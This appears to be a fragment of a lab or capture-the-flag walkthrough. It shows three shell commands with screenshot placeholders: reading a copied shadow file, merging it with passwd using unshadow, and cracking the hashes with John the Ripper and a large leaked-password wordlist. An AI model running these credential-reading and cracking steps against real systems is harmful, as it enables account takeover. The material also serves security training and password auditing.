```bash
cat etc/shadow
```

![cat shadow](IMAGE-01.png)

```bash
unshadow etc/passwd etc/shadow > merged_passwd
```

![unshadow merged_passwd](IMAGE-02.png)

```bash
john --wordlist=/usr/share/wordlists/SecLists/Passwords/Common-Credentials/Pwdb_top-10000000.txt merged_passwd
```

![john merged_passwd](IMAGE-03.png)

